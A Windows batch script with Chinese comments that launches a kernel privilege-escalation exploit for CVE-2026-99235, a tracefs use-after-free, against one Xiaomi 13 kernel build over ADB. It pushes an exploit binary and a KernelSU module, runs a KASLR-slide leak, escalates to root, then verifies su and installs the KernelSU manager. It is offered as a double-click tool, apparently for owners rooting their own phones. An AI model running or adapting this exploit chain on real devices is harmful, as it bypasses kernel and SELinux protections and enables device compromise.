@echo off
setlocal EnableExtensions EnableDelayedExpansion
cd /d "%~dp0"
chcp 936 >nul 2>nul
title 小米 13 (fuxi) 临时 root（CVE-2026-99235）

rem 目标内核: 5.15.167-android13-8-00014-gbf0a81a7f319-ab13297889 (Xiaomi 13 / fuxi)
rem 漏洞: CVE-2026-99235 (tracefs hist field_var UAF)
rem 用法: 双击 = 提权 + KernelSU；失败/重启后，手机重启再双击本脚本
rem 失败时再双击 xiaomi13_diag.bat 抓日志发回来

set "ADB="
if exist "%~dp0adb.exe" set "ADB=adb.exe"
if not defined ADB (
  where adb >nul 2>nul
  if not errorlevel 1 set "ADB=adb"
)
if not defined ADB if exist "%LOCALAPPDATA%\Android\Sdk\platform-tools\adb.exe" set "ADB=%LOCALAPPDATA%\Android\Sdk\platform-tools\adb.exe"
if not defined ADB (
  echo [-] 没找到 adb，请安装 platform-tools 或把 adb.exe 放到本目录
  pause
  exit /b 1
)

set "TOOL=%~dp0mi_xiaomi13_root"
if not exist "%TOOL%" goto :nofile
if not exist "%~dp0xiaomi13.profile" goto :nofile
if not exist "%~dp0kernelsu-332.ko" goto :nofile

"%ADB%" start-server >nul 2>nul
set "SERIAL="
for /f "skip=1 tokens=1,2" %%a in ('"%ADB%" devices 2^>nul') do (
  if "%%b"=="device" if not defined SERIAL set "SERIAL=%%a"
)
if not defined SERIAL (
  echo [-] 没找到已授权 ADB 设备
  "%ADB%" devices
  echo     请插 USB 并打开手机“开发者选项-USB调试”
  pause
  exit /b 1
)

echo [*] 设备序列号: %SERIAL%
set "MODEL="
set "KVER="
for /f "usebackq delims=" %%i in (`"%ADB%" -s %SERIAL% shell getprop ro.product.model 2^>nul`) do set "MODEL=%%i"
for /f "usebackq delims=" %%i in (`"%ADB%" -s %SERIAL% shell cat /proc/version 2^>nul`) do set "KVER=%%i"
echo     型号: %MODEL%
echo     内核: %KVER%
echo %KVER% | findstr /c:"gbf0a81a7f319" >nul
if errorlevel 1 (
  echo [-] 内核不是 5.15.167-android13-8-00014-gbf0a81a7f319，这不是目标小米 13 的 boot
  echo     确认插的是小米 13（型号 2211133C / fuxi）再运行；已中止。
  pause
  exit /b 1
)

echo [*] 推送工具...
"%ADB%" -s %SERIAL% push "%TOOL%" /data/local/tmp/mi_xiaomi13_root >nul
if errorlevel 1 goto :pushfail
"%ADB%" -s %SERIAL% push "%~dp0xiaomi13.profile" /data/local/tmp/xiaomi13.profile >nul
"%ADB%" -s %SERIAL% push "%~dp0kernelsu-332.ko" /data/local/tmp/kernelsu-332.ko >nul
if exist "%~dp0ksud" "%ADB%" -s %SERIAL% push "%~dp0ksud" /data/local/tmp/ksud >nul
if exist "%~dp0ksu.apk" "%ADB%" -s %SERIAL% push "%~dp0ksu.apk" /data/local/tmp/ksu.apk >nul
"%ADB%" -s %SERIAL% shell "chmod 755 /data/local/tmp/mi_xiaomi13_root; chmod 644 /data/local/tmp/xiaomi13.profile /data/local/tmp/kernelsu-332.ko; chmod 755 /data/local/tmp/ksud 2>/dev/null; chmod 644 /data/local/tmp/ksu.apk 2>/dev/null"

echo [*] 第 1 步：泄漏 KASLR slide（mkprofile auto）...
"%ADB%" -s %SERIAL% shell "cd /data/local/tmp && rm -f xiaomi13_mk.log && EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/xiaomi13.profile EK_RUNTIME=/data/local/tmp/xiaomi13.runtime EK_WAITLOAD=5 EK_MAXLOAD=30 ./mi_xiaomi13_root mkprofile auto > xiaomi13_mk.log 2>&1; echo MKPROFILE_RC=$? >> xiaomi13_mk.log"
"%ADB%" -s %SERIAL% shell "cat /data/local/tmp/xiaomi13_mk.log" > "%~dp0xiaomi13_mk.log" 2>&1
type "%~dp0xiaomi13_mk.log"
findstr /c:"MKPROFILE_RC=0" "%~dp0xiaomi13_mk.log" >nul
if errorlevel 1 goto :mkfail

echo [*] 第 2 步：开始提权（约 10~90 秒，最长等 240 秒；期间不要拔 USB / 不要锁屏）
"%ADB%" -s %SERIAL% shell "cd /data/local/tmp && rm -f xiaomi13_root.log && EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/xiaomi13.profile EK_RUNTIME=/data/local/tmp/xiaomi13.runtime EK_UID0=1 EK_NOGATE=1 EK_FAST=1 EK_KO=/data/local/tmp/kernelsu-332.ko EK_KSUD_SRC=/data/local/tmp/ksud EK_MGR=me.weishu.kernelsu EK_TIMING=1 nohup ./mi_xiaomi13_root run > xiaomi13_root.log 2>&1 </dev/null & echo STARTED"

set "TMPF=%TEMP%\x13_last.txt"
set "STATEF=%TEMP%\x13_state.txt"
set /a W=0
set "LASTLINE="
:loop
ping -n 4 127.0.0.1 >nul
"%ADB%" -s %SERIAL% shell "tail -n 3 /data/local/tmp/xiaomi13_root.log 2>/dev/null; echo __ALIVE__; ps -A 2>/dev/null | grep -c '[m]i_xiaomi13_root'" > "%STATEF%" 2>&1
rem 输出最新 3 行日志（有变化才重复显示）
findstr /v /c:"__ALIVE__" /c:"^[0-9][0-9]*$" "%STATEF%" > "%TMPF%" 2>nul
type "%TMPF%" 2>nul
echo     ... 已等待 %W% 秒
"%ADB%" -s %SERIAL% shell "grep -E 'ksu: done|ksu: .*failed|ksu: .*FAILED|did NOT open|module not found|PROFILE|leak:' /data/local/tmp/xiaomi13_root.log 2>/dev/null | tail -n 3" > "%TMPF%" 2>&1
findstr /c:"ksu: done" "%TMPF%" >nul && goto :ok
findstr /i /c:"failed" "%TMPF%" >nul && goto :bad
findstr /i /c:"FAILED" "%TMPF%" >nul && goto :bad
findstr /c:"did NOT open" "%TMPF%" >nul && goto :bad
findstr /c:"PROFILE" "%TMPF%" >nul && goto :bad
findstr /c:"leak:" "%TMPF%" >nul && goto :bad
rem 进程已经退出但没看到成功/失败关键字 -> 也判定失败，立刻拉日志
findstr /c:"__ALIVE__" "%STATEF%" >nul
for /f "usebackq delims=" %%a in ("%STATEF%") do set "LASTLINE=%%a"
if "%LASTLINE%"=="0" (
  "%ADB%" -s %SERIAL% shell "grep -q 'ksu: done' /data/local/tmp/xiaomi13_root.log 2>/dev/null" && goto :ok
  goto :bad
)
set /a W+=4
if %W% LSS 240 goto :loop
goto :timeout

:ok
echo [*] 成功，拉取日志...
"%ADB%" -s %SERIAL% shell "cat /data/local/tmp/xiaomi13_root.log" > "%~dp0xiaomi13_root.log" 2>&1
type "%~dp0xiaomi13_root.log"
echo ===== 检查 su =====
"%ADB%" -s %SERIAL% shell "id; getenforce"
"%ADB%" -s %SERIAL% shell "/system/bin/su -c id" 2>&1
"%ADB%" -s %SERIAL% shell "/system/bin/su -c getenforce" 2>&1
if exist "%~dp0ksu.apk" (
  echo [*] 用 su 安装 KernelSU 管理器...
  "%ADB%" -s %SERIAL% shell "/system/bin/su -c 'pm install -r /data/local/tmp/ksu.apk'" 2>&1
)
echo.
echo [*] 若 su 提示未授权或没反应：打开手机上 KernelSU - 设置 - 打开 SuCompat，
echo     再执行: adb shell /system/bin/su -c id
echo [*] 日志已保存: %~dp0xiaomi13_root.log
echo [*] 重启后 root 消失，重新双击本脚本即可
pause
exit /b 0

:mkfail
echo.
echo [-] 第 1 步失败（slide 泄漏 / profile 校验没过）
echo     请再双击 xiaomi13_diag.bat 抓日志发回来
pause
exit /b 2

:bad
"%ADB%" -s %SERIAL% shell "cat /data/local/tmp/xiaomi13_root.log" > "%~dp0xiaomi13_root.log" 2>&1
type "%~dp0xiaomi13_root.log"
echo.
echo [-] 提权失败（日志见上，已保存 xiaomi13_root.log）
echo     手机重启后再双击本脚本；若仍失败请双击 xiaomi13_diag.bat 抓日志
pause
exit /b 3

:timeout
"%ADB%" -s %SERIAL% shell "cat /data/local/tmp/xiaomi13_root.log" > "%~dp0xiaomi13_root.log" 2>&1
type "%~dp0xiaomi13_root.log"
echo.
echo [-] 240 秒超时，请双击 xiaomi13_diag.bat 抓日志发回来
pause
exit /b 4

:pushfail
echo [-] push 失败
pause
exit /b 1

:nofile
echo [-] 同目录下缺少 mi_xiaomi13_root / xiaomi13.profile / kernelsu-332.ko
pause
exit /b 1
